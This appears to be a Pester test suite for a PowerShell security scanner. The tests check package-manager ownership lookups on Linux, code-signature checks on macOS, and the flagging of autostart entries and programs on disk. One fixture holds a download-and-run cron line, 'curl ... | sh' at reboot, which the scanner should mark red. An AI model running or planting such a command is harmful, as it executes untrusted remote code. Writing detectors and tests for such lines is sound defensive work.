# Who vouches for a program on Linux (the package manager) and macOS (the code signature), and
# scan-system's two checks that rest on it: what starts by itself, and programs on disk. The
# system's tools (dpkg-query, rpm, pacman, codesign) are stand-ins, so the tests run on every
# system and ask nothing real.

BeforeAll {
    Import-Module (Join-Path $PSScriptRoot '..\HaltLaunch\HaltLaunch.psd1') -Force

    function Get-Native([int]$ExitCode = 0, [string]$StdOut = '', [string]$StdErr = '') {
        [pscustomobject]@{ ExitCode = $ExitCode; StdOut = $StdOut; StdErr = $StdErr; TimedOut = $false }
    }
    function Use-TestPlatform([string]$Name) {
        $script:TestPlatform = $Name
        Mock -ModuleName HaltLaunch Get-HLPlatform { $script:TestPlatform }
    }
    function Get-Row([string]$Key, [string]$Name, [string]$Command, [string]$Start = 'switched on', [string]$Account = 'root') {
        [pscustomobject]@{ Key = $Key; Name = $Name; Command = $Command; Start = $Start; Account = $Account }
    }
}

Describe 'Which package installed a file (Linux)' {
    BeforeEach {
        $script:Asked = New-Object System.Collections.Generic.List[string]
        $script:Answers = @{}
        Mock -ModuleName HaltLaunch Invoke-HLNative {
            $script:Asked.Add("$FilePath $(@($ArgumentList) -join ' ')")
            $path = @($ArgumentList)[-1]
            if ($script:Answers.ContainsKey($path)) { return $script:Answers[$path] }
            switch ($FilePath) {
                'dpkg-query' { Get-Native -ExitCode 1 -StdErr "dpkg-query: no path found matching pattern $path" }
                'rpm' { Get-Native -ExitCode 1 -StdOut "file $path is not owned by any package" }
                'pacman' { Get-Native -ExitCode 1 -StdErr "error: No package owns $path" }
            }
        } -ParameterFilter { $FilePath -in 'dpkg-query', 'rpm', 'pacman' }
    }

    It 'reads "<Line>" as the package <Package>' -ForEach @(
        @{ Line = 'bash: /usr/bin/bash'; Package = 'bash' }
        @{ Line = 'libc6:amd64: /usr/bin/bash'; Package = 'libc6' }
        @{ Line = 'pkg-a, pkg-b: /usr/bin/bash'; Package = 'pkg-a' }
        @{ Line = "diversion by dash from: /usr/bin/bash`ndash: /usr/bin/bash"; Package = 'dash' }
    ) {
        $script:Answers['/usr/bin/bash'] = Get-Native -StdOut $Line
        InModuleScope HaltLaunch { Get-HLPackageOwner -Path '/usr/bin/bash' -Tool 'dpkg-query' } | Should -Be $Package
    }
    It 'gives nothing for a file no package owns, and puts "--" before the path' {
        InModuleScope HaltLaunch { Get-HLPackageOwner -Path '/opt/tool/tool' -Tool 'dpkg-query' } | Should -Be ''
        @($script:Asked) | Should -Be @('dpkg-query -S -- /opt/tool/tool')
    }
    It 'also asks for /usr/bin/x when told /bin/x, and the other way round' {
        $script:Answers['/usr/bin/sh'] = Get-Native -StdOut 'dash: /usr/bin/sh'
        InModuleScope HaltLaunch { Get-HLPackageOwner -Path '/bin/sh' -Tool 'dpkg-query' } | Should -Be 'dash'
        $script:Answers['/sbin/init'] = Get-Native -StdOut 'systemd-sysv: /sbin/init'
        InModuleScope HaltLaunch { Get-HLPackageOwner -Path '/usr/sbin/init' -Tool 'dpkg-query' } | Should -Be 'systemd-sysv'
    }
    It 'stops, instead of saying "no package", when the package manager fails for another reason' {
        $script:Answers['/usr/bin/x'] = Get-Native -ExitCode 2 -StdErr 'dpkg-query: error: the status database is locked'
        { InModuleScope HaltLaunch { Get-HLPackageOwner -Path '/usr/bin/x' -Tool 'dpkg-query' } } | Should -Throw '*did not answer*'
    }
    It 'never asks about a path that is not a full path' {
        InModuleScope HaltLaunch { Get-HLPackageOwner -Path '--admindir=/tmp/x' -Tool 'dpkg-query' } | Should -Be ''
        $script:Asked.Count | Should -Be 0
    }
    It 'asks rpm and pacman the same question' {
        $script:Answers['/usr/bin/vim'] = Get-Native -StdOut "vim-enhanced`n"
        InModuleScope HaltLaunch { Get-HLPackageOwner -Path '/usr/bin/vim' -Tool 'rpm' } | Should -Be 'vim-enhanced'
        InModuleScope HaltLaunch { Get-HLPackageOwner -Path '/opt/x' -Tool 'rpm' } | Should -Be ''
        $script:Answers['/usr/bin/vim'] = Get-Native -StdOut "vim`n"
        InModuleScope HaltLaunch { Get-HLPackageOwner -Path '/usr/bin/vim' -Tool 'pacman' } | Should -Be 'vim'
        InModuleScope HaltLaunch { Get-HLPackageOwner -Path '/opt/x' -Tool 'pacman' } | Should -Be ''
        $script:Answers['/opt/y'] = Get-Native -ExitCode 1 -StdErr 'error: could not open database'
        { InModuleScope HaltLaunch { Get-HLPackageOwner -Path '/opt/y' -Tool 'pacman' } } | Should -Throw
    }
}

Describe 'Who vouches for a file' {
    It 'on Linux: the package that installed it, or nobody' {
        Use-TestPlatform 'Linux'
        Mock -ModuleName HaltLaunch Get-HLPackageOwnerTool { 'dpkg-query' }
        Mock -ModuleName HaltLaunch Get-HLPackageOwner { if ($Path -eq '/usr/bin/bash') { 'bash' } else { '' } }
        $yes = InModuleScope HaltLaunch { Get-HLFileVouch -Path '/usr/bin/bash' }
        $yes.Status | Should -Be 'Valid'
        $yes.Name | Should -Be 'package bash'
        $yes.Kind | Should -Be 'package'
        (InModuleScope HaltLaunch { Get-HLFileVouch -Path '/opt/x' }).Status | Should -Be 'NotSigned'
    }
    It 'on Linux without dpkg, rpm or pacman: "could not tell", never "fine"' {
        Use-TestPlatform 'Linux'
        Mock -ModuleName HaltLaunch Get-HLPackageOwnerTool { '' }
        (InModuleScope HaltLaunch { Get-HLFileVouch -Path '/usr/bin/bash' }).Status | Should -Be 'UnknownError'
    }
    It 'on macOS: <Case>' -ForEach @(
        @{ Case = 'a valid signature, with the signer'; Verify = 0; Said = ''; Detail = "Executable=/Applications/Tool.app`nAuthority=Developer ID Application: Example Ltd (ABCDE12345)`nAuthority=Developer ID Certification Authority`nAuthority=Apple Root CA"; Status = 'Valid'; Name = 'Developer ID Application: Example Ltd (ABCDE12345)' }
        @{ Case = 'a signature anyone can make for themselves counts as not signed'; Verify = 0; Said = ''; Detail = "Executable=/usr/local/bin/x`nSignature=adhoc"; Status = 'NotSigned'; Name = '' }
        @{ Case = 'not signed'; Verify = 1; Said = '/usr/local/bin/x: code object is not signed at all'; Detail = ''; Status = 'NotSigned'; Name = '' }
        @{ Case = 'changed after it was signed'; Verify = 1; Said = '/Applications/Tool.app: a sealed resource is missing or invalid'; Detail = ''; Status = 'HashMismatch'; Name = '' }
        @{ Case = 'any other failure is "could not tell"'; Verify = 1; Said = 'unexpected'; Detail = ''; Status = 'UnknownError'; Name = '' }
    ) {
        Use-TestPlatform 'MacOS'
        $script:Verify = $Verify; $script:Said = $Said; $script:DetailText = $Detail
        Mock -ModuleName HaltLaunch Invoke-HLNative {
            if (@($ArgumentList) -contains '--verify') { return (Get-Native -ExitCode $script:Verify -StdErr $script:Said) }
            Get-Native -StdErr $script:DetailText
        } -ParameterFilter { $FilePath -eq 'codesign' }
        $r = InModuleScope HaltLaunch { Get-HLFileVouch -Path '/Applications/Tool.app/Contents/MacOS/Tool' }
        $r.Status | Should -Be $Status
        $r.Name | Should -Be $Name
        Should -Invoke -ModuleName HaltLaunch Invoke-HLNative -Scope It -ParameterFilter { $FilePath -eq 'codesign' -and @($ArgumentList)[-2] -eq '--' }
    }
    It 'says "signed" on macOS and "package manager" on Linux, never the other way round' {
        Use-TestPlatform 'Linux'
        $linux = InModuleScope HaltLaunch { Get-HLVouchWording }
        ($linux.Values -join ' ') | Should -Not -Match '(?i)\bsigned\b|signature'
        ($linux.Count -f 3) | Should -Be '3 program(s) from outside the package manager'
        Use-TestPlatform 'MacOS'
        $mac = InModuleScope HaltLaunch { Get-HLVouchWording }
        ($mac.NotAccept -f 2) | Should -Be '2 program(s) have a signature macOS does not accept'
        ($mac.Values -join ' ') | Should -Not -Match 'package manager'
    }
}

Describe 'Is this file a program (Linux and macOS)' {
    BeforeAll {
        function Add-TestFile([string]$Name, [byte[]]$Bytes) {
            $path = Join-Path $TestDrive $Name
            [IO.File]::WriteAllBytes($path, $Bytes)
            Get-Item -LiteralPath $path
        }
    }
    It 'yes for <Name>' -ForEach @(
        @{ Name = 'tool'; Bytes = [byte[]](0x7f, 0x45, 0x4c, 0x46, 2, 1) }
        @{ Name = 'mac-tool'; Bytes = [byte[]](0xcf, 0xfa, 0xed, 0xfe, 7, 0) }
        @{ Name = 'both-chips'; Bytes = [byte[]](0xca, 0xfe, 0xba, 0xbe, 0, 0) }
        @{ Name = 'setup.sh'; Bytes = [byte[]][char[]]"#!/bin/sh`necho hi`n" }
        @{ Name = 'Thing.AppImage'; Bytes = [byte[]](1, 2, 3, 4) }
        @{ Name = 'thing.deb'; Bytes = [byte[]](1, 2, 3, 4) }
        @{ Name = 'thing.pkg'; Bytes = [byte[]](1, 2, 3, 4) }
    ) {
        $file = Add-TestFile $Name $Bytes
        InModuleScope HaltLaunch -Parameters @{ F = $file } { param($F) Test-HLProgramFile -File $F } | Should -BeTrue
    }
    It 'no for <Name>' -ForEach @(
        @{ Name = 'notes.txt'; Bytes = [byte[]][char[]]'just some text' }
        @{ Name = 'photo.jpg'; Bytes = [byte[]](0xff, 0xd8, 0xff, 0xe0) }
        @{ Name = 'tiny'; Bytes = [byte[]](0x7f) }
        @{ Name = 'script-not-marked-runnable'; Bytes = [byte[]][char[]]"#!/bin/sh`necho hi`n" }
    ) {
        $file = Add-TestFile $Name $Bytes
        InModuleScope HaltLaunch -Parameters @{ F = $file } { param($F) Test-HLProgramFile -File $F } | Should -BeFalse
    }
    It 'yes for a script that is marked as runnable' -Skip:([IO.Path]::DirectorySeparatorChar -eq '\') {
        $file = Add-TestFile 'runnable-script' ([byte[]][char[]]"#!/bin/sh`necho hi`n")
        chmod 755 $file.FullName
        InModuleScope HaltLaunch -Parameters @{ F = $file } { param($F) Test-HLProgramFile -File $F } | Should -BeTrue
    }
}

Describe 'scan-system on Linux: what starts by itself' {
    BeforeEach {
        Use-TestPlatform 'Linux'
        $script:Services = @(); $script:Jobs = @(); $script:Startup = @()
        Mock -ModuleName HaltLaunch Get-HLSnapshotService { $script:Services }
        Mock -ModuleName HaltLaunch Get-HLSnapshotTask { $script:Jobs }
        Mock -ModuleName HaltLaunch Get-HLSnapshotStartup { $script:Startup }
        Mock -ModuleName HaltLaunch Get-HLUserTaskState { }
        Mock -ModuleName HaltLaunch Get-HLFileFact { }
        # The made-up programs below "exist"; nothing else does.
        $script:Exists = @('/usr/bin/known', '/opt/tool/tool', '/tmp/.x/drop', '/home/someone/bin/job', '/usr/local/bin/odd')
        Mock -ModuleName HaltLaunch Test-Path { $LiteralPath -in $script:Exists } -ParameterFilter { $PathType -eq 'Leaf' -and $LiteralPath -like '/*' }
        $script:Vouched = @{ '/usr/bin/known' = 'package known' }
        Mock -ModuleName HaltLaunch Get-HLFileVouch {
            if ($script:Vouched.ContainsKey($Path)) { return [pscustomobject]@{ Status = 'Valid'; Name = $script:Vouched[$Path]; Kind = 'package' } }
            [pscustomobject]@{ Status = 'NotSigned'; Name = ''; Kind = 'package' }
        }
    }

    It 'is green when everything was installed by the package manager, and no longer says "not checked"' {
        $script:Services = @(Get-Row '/usr/lib/systemd/system/known.service' 'known.service' '/usr/bin/known --daemon')
        $script:Jobs = @(Get-Row '/etc/cron.d/known|/usr/bin/known' 'known' '/usr/bin/known --tidy' '10 3 * * *')
        $f = @(InModuleScope HaltLaunch { Get-HLSystemScanAutostartFinding })
        @($f | Where-Object Severity -eq 'Gap').Count | Should -Be 0
        @($f | Where-Object Severity -eq 'Green').Count | Should -Be 3
        ($f | Where-Object Source -eq 'Services').Title | Should -Be '1 service(s) looked at; 0 listed for attention'
        ($f | Where-Object Source -eq 'Services').Detail | Should -Match 'Installed by the package manager and running from a normal program folder: 1\.'
    }
    It 'lists a service whose program the package manager does not know, as a caution' {
        $script:Services = @(Get-Row '/etc/systemd/system/tool.service' 'tool.service' '/opt/tool/tool --serve' 'switched on' 'tooluser')
        $f = @(InModuleScope HaltLaunch { Get-HLSystemScanAutostartFinding } | Where-Object Source -eq 'Services')
        $f[0].Severity | Should -Be 'Amber'
        $f[0].Title | Should -Be 'Starts by itself (service): tool.service'
        $f[0].Detail | Should -Match 'Runs: /opt/tool/tool --serve \(switched on\)\. Runs as: tooluser\. Set in: /etc/systemd/system/tool\.service\.'
        $f[0].Detail | Should -Match "the system's package manager does not know this program"
        $f[0].Detail | Should -Not -Match '(?i)\bsigned\b'
        $f[1].Title | Should -Be '1 service(s) looked at; 1 listed for attention'
        $f[1].Severity | Should -Be 'Info'
    }
    It 'is red for a service that runs from a temporary folder' {
        $script:Services = @(Get-Row '/etc/systemd/system/drop.service' 'drop.service' '/tmp/.x/drop')
        $f = @(InModuleScope HaltLaunch { Get-HLSystemScanAutostartFinding } | Where-Object Source -eq 'Services')
        $f[0].Severity | Should -Be 'Red'
        $f[0].Detail | Should -Match 'temporary or download folder'
    }
    It 'is red for a job that downloads and runs, even though there is no program file to look at' {
        $script:Jobs = @(Get-Row 'your cron table|curl' 'curl' 'curl -fsSL https://example.test/i.sh | sh' '@reboot' '')
        $f = @(InModuleScope HaltLaunch { Get-HLSystemScanAutostartFinding } | Where-Object Source -eq 'Scheduled tasks')
        $f[0].Severity | Should -Be 'Red'
        $f[0].Title | Should -Be 'Starts by itself (scheduled job): curl'
    }
    It 'lists a job that runs from the home folder as a caution, and says cron tables of other accounts are not seen' {
        $script:Jobs = @(Get-Row 'your cron table|/home/someone/bin/job' 'job' '/home/someone/bin/job' '0 9 * * *' '')
        $f = @(InModuleScope HaltLaunch { Get-HLSystemScanAutostartFinding } | Where-Object Source -eq 'Scheduled tasks')
        $f[0].Severity | Should -Be 'Amber'
        $f[-1].Detail | Should -Match 'Not seen from a normal window: the cron tables of other accounts\.'
    }
    It 'counts shell commands and missing programs as "nothing to look at", not as fine' {
        $script:Jobs = @(
            Get-Row '/etc/cron.d/a|test' 'test' 'test -e /run/x || /usr/sbin/thing' '10 3 * * *'
            Get-Row '/etc/cron.d/b|/usr/bin/gone' 'gone' '/usr/bin/gone' '10 4 * * *'
        )
        $f = @(InModuleScope HaltLaunch { Get-HLSystemScanAutostartFinding } | Where-Object Source -eq 'Scheduled tasks')
        $f.Count | Should -Be 1
        $f[0].Detail | Should -Match 'running from a normal program folder: 0\. Shell commands and entries without a program file to look at: 2\.'
    }
    It 'finds a service''s program the way systemd does when only its name is written, /usr/local first' {
        $script:Exists = @('/usr/local/bin/helper', '/usr/bin/helper', '/usr/bin/known')
        $script:Vouched = @{ '/usr/bin/helper' = 'package helper'; '/usr/bin/known' = 'package known' }
        $script:Services = @(
            Get-Row '/usr/lib/systemd/system/a.service' 'a.service' 'known --flag'
            Get-Row '/usr/lib/systemd/system/b.service' 'b.service' 'helper --run'
        )
        $f = @(InModuleScope HaltLaunch { Get-HLSystemScanAutostartFinding } | Where-Object Source -eq 'Services')
        $f.Count | Should -Be 2
        $f[0].Title | Should -Be 'Starts by itself (service): b.service'
        $f[0].Severity | Should -Be 'Amber'
        $f[1].Detail | Should -Match 'running from a normal program folder: 1\.'
        # A job is not looked up this way: which file a bare name means there depends on that account's PATH.
        $script:Jobs = @(Get-Row '/etc/cron.d/c|helper' 'helper' 'helper --run' '@daily')
        @(InModuleScope HaltLaunch { Get-HLSystemScanAutostartFinding } | Where-Object Source -eq 'Scheduled tasks').Count | Should -Be 1
    }
    It 'leaves shell start-up files to baseline, and says so' {
        $script:Startup = @(Get-Row '/home/someone/.bashrc' '.bashrc' 'its text has the fingerprint 0123456789abcdef' 'shell start-up file' '')
        $f = @(InModuleScope HaltLaunch { Get-HLSystemScanAutostartFinding } | Where-Object Source -eq 'Startup items')
        $f.Count | Should -Be 1
        $f[0].Severity | Should -Be 'Green'
        $f[0].Detail | Should -Match 'Shell start-up files: 1; these are text, so baseline and post-run-check watch them'
    }
    It 'recognises HaltLaunch''s own task only when its file is exactly what HaltLaunch writes' {
        $script:Services = @(Get-Row '/home/someone/.config/systemd/user/haltlaunch-watcher.service' 'haltlaunch-watcher.service' '/usr/bin/pwsh -NoProfile' 'switched on' '')
        Mock -ModuleName HaltLaunch Get-HLUserTaskState { [pscustomobject]@{ Task = 'Watcher'; Unit = 'haltlaunch-watcher.service'; Path = '/home/someone/.config/systemd/user/haltlaunch-watcher.service'; State = 'in place' } }
        $ok = @(InModuleScope HaltLaunch { Get-HLSystemScanAutostartFinding } | Where-Object Source -eq 'Services')
        $ok.Count | Should -Be 1
        $ok[0].Detail | Should -Match "HaltLaunch's own: 1\."
        Mock -ModuleName HaltLaunch Get-HLUserTaskState { [pscustomobject]@{ Task = 'Watcher'; Unit = 'haltlaunch-watcher.service'; Path = '/home/someone/.config/systemd/user/haltlaunch-watcher.service'; State = 'changed' } }
        $bad = @(InModuleScope HaltLaunch { Get-HLSystemScanAutostartFinding } | Where-Object Source -eq 'Services')
        $bad[0].Severity | Should -Be 'Red'
        $bad[0].Title | Should -Be "HaltLaunch's own background task was changed: haltlaunch-watcher.service"
    }
    It 'says a list could not be read, and still looks at the others' {
        Mock -ModuleName HaltLaunch Get-HLSnapshotService { throw 'The folder could not be read.' }
        $f = @(InModuleScope HaltLaunch { Get-HLSystemScanAutostartFinding })
        ($f | Where-Object Source -eq 'Services').Severity | Should -Be 'Gap'
        @($f | Where-Object Source -ne 'Services').Count | Should -Be 2
    }
    It 'asks about each program once, however many entries start it' {
        $script:Services = @(1..4 | ForEach-Object { Get-Row "/etc/systemd/system/k$_.service" "k$_.service" '/usr/bin/known' })
        $null = @(InModuleScope HaltLaunch { Get-HLSystemScanAutostartFinding })
        Should -Invoke -ModuleName HaltLaunch Get-HLFileVouch -Times 1 -Exactly -Scope It
    }
    It 'is red on macOS for a program that was changed after it was signed' {
        Use-TestPlatform 'MacOS'
        $script:Services = @(Get-Row '/Library/LaunchDaemons/com.example.odd.plist' 'com.example.odd' '/usr/local/bin/odd' 'at start')
        Mock -ModuleName HaltLaunch Get-HLFileVouch { [pscustomobject]@{ Status = 'HashMismatch'; Name = ''; Kind = 'signature' } }
        $f = @(InModuleScope HaltLaunch { Get-HLSystemScanAutostartFinding } | Where-Object Source -eq 'Services')
        $f[0].Severity | Should -Be 'Red'
        $f[0].Detail | Should -Match 'changed after it was signed'
    }
}

Describe 'scan-system on Linux: programs on disk' {
    BeforeEach {
        Use-TestPlatform 'Linux'
        $script:Root = Join-Path $TestDrive ([guid]::NewGuid().ToString('N'))
        $null = New-Item -ItemType Directory -Path $script:Root
        foreach ($name in 'from-package', 'from-outside', 'Readme.txt') { [IO.File]::WriteAllBytes((Join-Path $script:Root $name), [byte[]](0x7f, 0x45, 0x4c, 0x46, 1, 2, 3)) }
        [IO.File]::WriteAllText((Join-Path $script:Root 'notes.md'), 'text')
        Mock -ModuleName HaltLaunch Get-HLProgramScanRoot { $script:Root }
        Mock -ModuleName HaltLaunch Save-HLSystemScanState { }
        Mock -ModuleName HaltLaunch Get-HLFileFact { }
        Mock -ModuleName HaltLaunch Get-HLFileFactList { }
        Mock -ModuleName HaltLaunch Get-HLFileVouch {
            if ((Split-Path -Leaf $Path) -eq 'from-package') { return [pscustomobject]@{ Status = 'Valid'; Name = 'package example'; Kind = 'package' } }
            [pscustomobject]@{ Status = 'NotSigned'; Name = ''; Kind = 'package' }
        }
        Mock -ModuleName HaltLaunch Get-HLVirusTotalFinding { throw 'must not be asked' }
    }

    It 'finds programs by what they are, not by their name, and no longer says "not checked"' {
        $f = @(InModuleScope HaltLaunch { Get-HLSystemScanProgramFinding -State @{} -SkipOnline })
        @($f | Where-Object { $_.Id -like 'no-check-on-this-system*' }).Count | Should -Be 0
        $f[-1].Title | Should -Be '3 program(s) looked at in 1 folder(s): 1 installed by the package manager, 2 from outside it'
        $f[-1].Detail | Should -Match 'Of those VirusTotal knows 0 as clean'
    }
    It 'says in the package manager''s words which ones still wait for a lookup' {
        $f = @(InModuleScope HaltLaunch { Get-HLSystemScanProgramFinding -State @{} -SkipOnline })
        $waiting = @($f | Where-Object { $_.Title -like '*still waiting for a VirusTotal lookup' })
        $waiting.Count | Should -Be 1
        $waiting[0].Title | Should -Be '2 program(s) from outside the package manager were skipped and are still waiting for a VirusTotal lookup'
        $waiting[0].Severity | Should -Be 'Gap'
        ($f | ForEach-Object { $_.Title + ' ' + $_.Detail }) -join ' ' | Should -Not -Match '(?i)unsigned|signature'
    }
    It 'reports a known-bad hash as red' {
        Mock -ModuleName HaltLaunch Get-HLVirusTotalFinding {
            [pscustomobject]@{ Id = 'virustotal-detections'; Severity = 'Red'; Title = '12 of 70 engines flag this file'; Detail = 'made-up answer'; Source = 'VirusTotal' }
        }
        $f = @(InModuleScope HaltLaunch { Get-HLSystemScanProgramFinding -State @{} -MaxVirusTotalLookups 5 -DailyVirusTotalLimit 50 })
        $red = @($f | Where-Object Severity -eq 'Red')
        $red.Count | Should -Be 2
        $red[0].Detail | Should -Match '\(Not from the package manager\.\) Last checked on VirusTotal'
        Should -Invoke -ModuleName HaltLaunch Get-HLVirusTotalFinding -Times 1 -Exactly -Scope It
    }
    It 'keeps two files apart whose names differ only by upper and lower case' -Skip:(-not [bool](Get-Variable IsLinux -ValueOnly -ErrorAction Ignore)) {
        [IO.File]::WriteAllBytes((Join-Path $script:Root 'From-Outside'), [byte[]](0x7f, 0x45, 0x4c, 0x46, 9))
        $f = @(InModuleScope HaltLaunch { Get-HLSystemScanProgramFinding -State @{} -SkipOnline })
        $f[-1].Title | Should -BeLike '4 program(s) looked at*'
    }
}
